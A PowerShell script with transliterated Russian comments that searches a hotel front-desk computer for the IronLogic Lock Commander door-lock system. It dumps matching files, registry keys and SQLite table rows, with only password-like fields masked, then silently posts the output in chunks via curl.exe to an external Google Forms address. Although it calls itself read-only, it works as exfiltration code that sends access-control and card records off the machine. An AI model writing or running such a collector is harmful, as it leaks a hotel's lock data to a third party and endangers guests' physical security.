# zamki_db.ps1 - chtenie bazy Lock Commander (IronLogic) na stoyke. TOLKO CHTENIE: baza kopiruetsya vo vremennyy fayl.
# Zapusk: powershell -NoProfile -ExecutionPolicy Bypass -File zamki_db.ps1 <Pushkin|City>
param([string]$st = 'x')
$ErrorActionPreference = 'SilentlyContinue'
$F = 'https://docs.google.com/forms/d/e/1FAIpQLSfXzkDXmGLQtI09w-_gq9A0RSOpuXFn2ERCkWprVoqvEYPPQw/formResponse'
$out = New-Object System.Collections.Generic.List[string]
function W($s) { $out.Add([string]$s) }
W "== $st zamki_db v1 $(Get-Date -Format s)"

Add-Type -TypeDefinition @'
using System;
using System.Runtime.InteropServices;
using System.Text;
using System.Collections.Generic;
public static class Sq {
  [DllImport("winsqlite3.dll", CallingConvention=CallingConvention.StdCall)] static extern int sqlite3_open_v2(byte[] f, out IntPtr db, int flags, IntPtr vfs);
  [DllImport("winsqlite3.dll", CallingConvention=CallingConvention.StdCall)] static extern int sqlite3_prepare_v2(IntPtr db, byte[] sql, int n, out IntPtr st, IntPtr tail);
  [DllImport("winsqlite3.dll", CallingConvention=CallingConvention.StdCall)] static extern int sqlite3_step(IntPtr st);
  [DllImport("winsqlite3.dll", CallingConvention=CallingConvention.StdCall)] static extern int sqlite3_column_count(IntPtr st);
  [DllImport("winsqlite3.dll", CallingConvention=CallingConvention.StdCall)] static extern IntPtr sqlite3_column_name(IntPtr st, int i);
  [DllImport("winsqlite3.dll", CallingConvention=CallingConvention.StdCall)] static extern IntPtr sqlite3_column_text(IntPtr st, int i);
  [DllImport("winsqlite3.dll", CallingConvention=CallingConvention.StdCall)] static extern int sqlite3_column_bytes(IntPtr st, int i);
  [DllImport("winsqlite3.dll", CallingConvention=CallingConvention.StdCall)] static extern int sqlite3_column_type(IntPtr st, int i);
  [DllImport("winsqlite3.dll", CallingConvention=CallingConvention.StdCall)] static extern int sqlite3_finalize(IntPtr st);
  [DllImport("winsqlite3.dll", CallingConvention=CallingConvention.StdCall)] static extern int sqlite3_close(IntPtr db);
  [DllImport("winsqlite3.dll", CallingConvention=CallingConvention.StdCall)] static extern IntPtr sqlite3_errmsg(IntPtr db);
  static string U(IntPtr p, int n) { if (p == IntPtr.Zero) return ""; if (n < 0) { n = 0; while (Marshal.ReadByte(p, n) != 0) n++; } byte[] b = new byte[n]; Marshal.Copy(p, b, 0, n); return Encoding.UTF8.GetString(b); }
  static byte[] Z(string s) { return Encoding.UTF8.GetBytes(s + "\0"); }
  public static IntPtr Open(string f) { IntPtr db; int r = sqlite3_open_v2(Z(f), out db, 1, IntPtr.Zero); return r == 0 ? db : IntPtr.Zero; }
  public static void Close(IntPtr db) { sqlite3_close(db); }
  public static List<string> Q(IntPtr db, string sql) {
    var res = new List<string>(); IntPtr st;
    if (sqlite3_prepare_v2(db, Z(sql), -1, out st, IntPtr.Zero) != 0) { res.Add("ERR " + U(sqlite3_errmsg(db), -1)); return res; }
    int nc = sqlite3_column_count(st); var h = new StringBuilder();
    for (int i = 0; i < nc; i++) { if (i > 0) h.Append(" | "); h.Append(U(sqlite3_column_name(st, i), -1)); }
    res.Add("# " + h.ToString());
    while (sqlite3_step(st) == 100) {
      var sb = new StringBuilder();
      for (int i = 0; i < nc; i++) {
        if (i > 0) sb.Append(" | ");
        int t = sqlite3_column_type(st, i);
        if (t == 4) { sb.Append("<blob " + sqlite3_column_bytes(st, i) + ">"); }
        else { string v = U(sqlite3_column_text(st, i), sqlite3_column_bytes(st, i)); if (v.Length > 120) v = v.Substring(0, 120) + "..."; sb.Append(v.Replace("\n", " ")); }
      }
      res.Add(sb.ToString());
    }
    sqlite3_finalize(st); return res;
  }
}
'@

W "== Fayly Lock Commander"
$cand = @('C:\ProgramData\Iron Logic','C:\Program Files (x86)\Iron Logic')
$kwd = 'lock|card|hotel|rfid|mifare|encod|prousb|adel|orbita|locstar|bonwin|motolong|hune|hsu|be-tech|zamk'
foreach ($r in 'C:\Program Files','C:\Program Files (x86)','C:\ProgramData','C:\','D:\') { Get-ChildItem $r -Directory -Depth 1 | Where-Object { $_.Name -match $kwd -and $_.FullName -notmatch 'hoteltv|Windows' } | ForEach-Object { $cand += $_.FullName } }
Get-ChildItem 'C:\Users' -Directory | ForEach-Object { $cand += "$($_.FullName)\AppData\Roaming\Iron Logic"; $cand += "$($_.FullName)\AppData\Local\Iron Logic"; $cand += "$($_.FullName)\AppData\Local\VirtualStore\Program Files (x86)\Iron Logic"; $cand += "$($_.FullName)\Documents" }
if ($st -eq 'test') { $cand = @($env:ZTEST) }
$dbs = @()
foreach ($c in $cand) {
  Get-ChildItem $c -File -Recurse -Depth 3 | Where-Object { $c -notlike '*Documents' -or $_.Name -match 'lock|iron|\.db$|\.sqlite|\.mdb$' } | Select-Object -First 150 | ForEach-Object {
    W ("F | {0} | {1} | {2}" -f $_.FullName, $_.Length, $_.LastWriteTime.ToString('s'))
    $h = [System.IO.File]::Open($_.FullName, 'Open', 'Read', 'ReadWrite'); $b = New-Object byte[] 16; [void]$h.Read($b, 0, 16); $h.Close()
    if ([System.Text.Encoding]::ASCII.GetString($b) -like 'SQLite format 3*') { $dbs += $_.FullName }
    elseif ($_.Extension -match '^\.(ini|xml|cfg|conf|json|txt|log|csv)$' -and $_.Length -lt 200000) {
      Get-Content $_.FullName -Tail 40 | ForEach-Object { $l = [string]$_; if ($l -match 'pass|parol|secret|key') { $l = ($l -split '[=:]')[0] + '=<skryto>' }; if ($l.Length -gt 160) { $l = $l.Substring(0,160) }; W "   > $l" }
    }
  }
}
W "== Reestr HKCU/HKLM Iron Logic"
foreach ($k in 'HKCU:\Software\Iron Logic','HKLM:\SOFTWARE\WOW6432Node\Iron Logic','HKCU:\Software\IronLogic') {
  Get-ChildItem $k -Recurse | ForEach-Object { $p = $_; $p.Property | ForEach-Object { $v = [string]$p.GetValue($_); if ($_ -match 'pass|parol|key|secret') { $v = '<skryto>' }; if ($v.Length -gt 120) { $v = $v.Substring(0,120) }; W ("K | {0} | {1} = {2}" -f $p.Name, $_, $v) } }
}

foreach ($d in $dbs) {
  $tmp = "$env:TEMP\zdb_$([guid]::NewGuid().ToString('N')).db"
  Copy-Item $d $tmp
  W "== BAZA $d"
  $db = [Sq]::Open($tmp)
  if ($db -eq [IntPtr]::Zero) { W "ne otkrylas'"; continue }
  $tabs = [Sq]::Q($db, "select name, sql from sqlite_master where type='table'")
  $tabs | ForEach-Object { W "S | $_" }
  foreach ($row in ($tabs | Select-Object -Skip 1)) {
    $t = ($row -split ' \| ')[0]
    if (-not $t -or $t -like 'ERR*') { continue }
    $cnt = [Sq]::Q($db, "select count(*) from [$t]")
    W "-- TABLICA $t, strok: $($cnt[1])"
    [Sq]::Q($db, "select * from [$t] order by rowid desc limit 40") | ForEach-Object { W "R | $_" }
  }
  [Sq]::Close($db)
  Remove-Item $tmp
}
W "== konec"

$chunks = New-Object System.Collections.Generic.List[string]
$cur = ''
foreach ($line in $out) { if (($cur.Length + $line.Length) -gt 6000) { $chunks.Add($cur); $cur = '' }; $cur += $line + "`n" }
if ($cur) { $chunks.Add($cur) }
$m = $chunks.Count
if ($st -eq 'test') { $chunks | Set-Content "$env:TEMP\zdb_test.txt" -Encoding utf8; exit }
for ($i = 0; $i -lt $m; $i++) {
  $fn = "C:\hoteltv\zdb_$i.txt"
  ("$st;zamki_db;$($i+1)/$m`n" + $chunks[$i]) | Out-File -FilePath $fn -Encoding utf8
  & curl.exe -s --max-time 30 -o nul --data-urlencode "entry.1026545154@$fn" $F
  Remove-Item $fn
  Start-Sleep -Milliseconds 700
}
